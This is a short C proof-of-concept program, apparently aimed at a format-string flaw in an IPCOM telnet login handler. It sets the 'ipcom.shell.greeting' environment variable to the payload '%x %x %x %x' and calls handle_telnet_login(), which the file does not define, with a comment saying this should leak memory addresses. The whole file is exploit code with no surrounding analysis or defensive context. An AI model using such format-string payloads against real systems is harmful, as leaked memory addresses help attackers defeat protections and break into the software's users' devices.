#include <stdio.h>
#include <stdlib.h>

int main() {
    // Simulate setting the environment variable to a malicious format string
    setenv("ipcom.shell.greeting", "%x %x %x %x", 1);
    
    // Call the vulnerable function
    handle_telnet_login(); // This should leak memory addresses
    return 0;
}
